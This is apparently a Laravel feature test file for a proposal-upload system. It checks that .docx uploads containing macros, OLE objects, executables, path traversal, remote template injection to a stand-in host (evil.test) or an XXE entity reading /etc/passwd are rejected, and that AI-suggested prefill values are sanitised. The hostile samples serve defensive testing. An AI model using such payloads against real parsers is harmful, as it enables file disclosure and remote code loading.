<?php

namespace Tests\Feature;

use App\Models\Office;
use App\Models\User;
use Illuminate\Foundation\Testing\RefreshDatabase;
use Illuminate\Http\UploadedFile;
use Illuminate\Support\Facades\Http;
use Illuminate\Support\Facades\Storage;
use PHPUnit\Framework\Attributes\DataProvider;
use Tests\Concerns\CreatesDocxFiles;
use Tests\TestCase;

/**
 * Uploads are refused when the .docx carries something dangerous, and the form is pre-filled from a clean one.
 */
class UploadSecurityTest extends TestCase
{
    use CreatesDocxFiles, RefreshDatabase;

    private User $sender;

    private Office $office;

    protected function setUp(): void
    {
        parent::setUp();

        Storage::fake('local');
        $this->office = Office::factory()->create(['name' => 'College of Computer Studies', 'code' => 'CCS']);
        $this->sender = User::factory()->sender()->create(['office_id' => $this->office->id]);
    }

    /**
     * @param  array<string, string>  $parts
     */
    #[DataProvider('maliciousPackages')]
    public function test_dangerous_documents_are_refused_and_logged(array $parts, string $reason)
    {
        $file = UploadedFile::fake()->createWithContent('proposal.docx', $this->docxBytes(['Project Background'], $parts));

        $this->actingAs($this->sender)
            ->postJson(route('sender.proposals.store'), ['title' => 'Bad', 'office_id' => $this->office->id, 'budget' => 1000, 'file' => $file])
            ->assertJsonValidationErrors(['file' => $reason]);

        $this->assertDatabaseCount('proposals', 0);
        $this->assertSame([], Storage::disk('local')->allFiles('proposals'));
        $this->assertDatabaseHas('audit_logs', ['action' => 'upload_rejected', 'user_id' => $this->sender->id]);
    }

    /**
     * @return array<string, array{array<string, string>, string}>
     */
    public static function maliciousPackages(): array
    {
        $rels = fn (string $relationship) => '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'.$relationship.'</Relationships>';

        return [
            'macros' => [['word/vbaProject.bin' => 'macro'], 'macros or ActiveX'],
            'ActiveX control' => [['word/activeX/activeX1.xml' => '<ax/>'], 'macros or ActiveX'],
            'embedded OLE object' => [['word/embeddings/oleObject1.bin' => 'ole'], 'embedded OLE object'],
            'embedded executable' => [['word/media/setup.exe' => 'MZ'], 'executable or script'],
            'path traversal entry' => [['../../public/shell.txt' => 'x'], 'unsafe path'],
            'remote template injection' => [[
                'word/_rels/settings.xml.rels' => $rels('<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="http://evil.test/t.dotm" TargetMode="External"/>'),
            ], 'external address'],
            'XML entity declarations' => [[
                'word/_rels/document.xml.rels' => '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'.$rels(''),
            ], 'entity declarations'],
        ];
    }

    public function test_a_document_with_ordinary_hyperlinks_and_images_is_accepted()
    {
        $file = UploadedFile::fake()->createWithContent('proposal.docx', $this->docxBytes(['Project Background', 'Women farmers.'], [
            'word/_rels/document.xml.rels' => '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
                .'<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://minsu.edu.ph" TargetMode="External"/></Relationships>',
            'word/media/image1.png' => 'png',
        ]));

        $this->actingAs($this->sender)
            ->postJson(route('sender.proposals.store'), ['title' => 'Good', 'office_id' => $this->office->id, 'budget' => 1000, 'file' => $file])
            ->assertSuccessful();
    }

    public function test_the_form_is_prefilled_from_the_document()
    {
        Http::fake(); // every field is in the document, so the AI is not asked
        Office::factory()->create(['name' => 'Gender and Development Office', 'code' => 'GAD']);
        $file = $this->docxUpload('IT-DAY.docx', [
            'PROJECT TITLE: IT DAY 2026',
            'PROPONENT: MINDORO STATE UNIVERSITY - BONGABONG CAMPUS',
            'TOTAL PROJECT COST : Php. 25,000.00',
            'The Gender and Development Office and the GAD focal person guide the GAD activities. GAD, GAD, GAD.',
            'Dean, College of Computer Studies',
        ]);

        $this->actingAs($this->sender)->postJson(route('sender.proposals.autofill'), ['file' => $file])
            ->assertOk()
            ->assertJsonPath('title', 'IT DAY 2026')
            ->assertJsonPath('office_id', $this->office->id)
            ->assertJsonPath('budget', 25000)
            ->assertJsonPath('sources.title', 'document');

        Http::assertNothingSent();
        $this->assertSame([], Storage::disk('local')->allFiles(), 'the analysed file is not kept');
    }

    public function test_prefill_checks_the_file_like_a_submission_and_is_for_proponents_only()
    {
        $this->postJson(route('sender.proposals.autofill'), ['file' => $this->docxUpload()])->assertUnauthorized();

        $bad = UploadedFile::fake()->createWithContent('proposal.docx', $this->docxBytes(['x'], ['word/vbaProject.bin' => 'macro']));
        $this->actingAs($this->sender)->postJson(route('sender.proposals.autofill'), ['file' => $bad])->assertJsonValidationErrors('file');

        $this->actingAs(User::factory()->scorer()->create())->postJson(route('sender.proposals.autofill'), ['file' => $this->docxUpload()])->assertForbidden();
    }

    public function test_the_assistant_fills_what_the_document_does_not_label_and_its_answer_is_checked()
    {
        config(['wgad.ai.provider' => 'gemini', 'wgad.ai.model' => 'gemini-3.5-flash-lite', 'wgad.ai.api.key' => 'k', 'wgad.ai.api.url' => 'https://ai.test/v1']);
        Http::fake(['https://ai.test/v1/chat/completions' => Http::response(['choices' => [['message' => ['content' => json_encode([
            'title' => '<b>Coastal Cleanup Drive</b>',
            'office_code' => 'NOPE',
            'budget' => -5,
        ])]]]])]);

        $this->actingAs($this->sender)->postJson(route('sender.proposals.autofill'), ['file' => $this->docxUpload('p.docx', ['A coastal cleanup drive for the barangay.'])])
            ->assertOk()
            ->assertJsonPath('title', 'Coastal Cleanup Drive')
            ->assertJsonPath('sources.title', 'assistant')
            ->assertJsonPath('office_id', null)
            ->assertJsonPath('budget', null);
    }
}
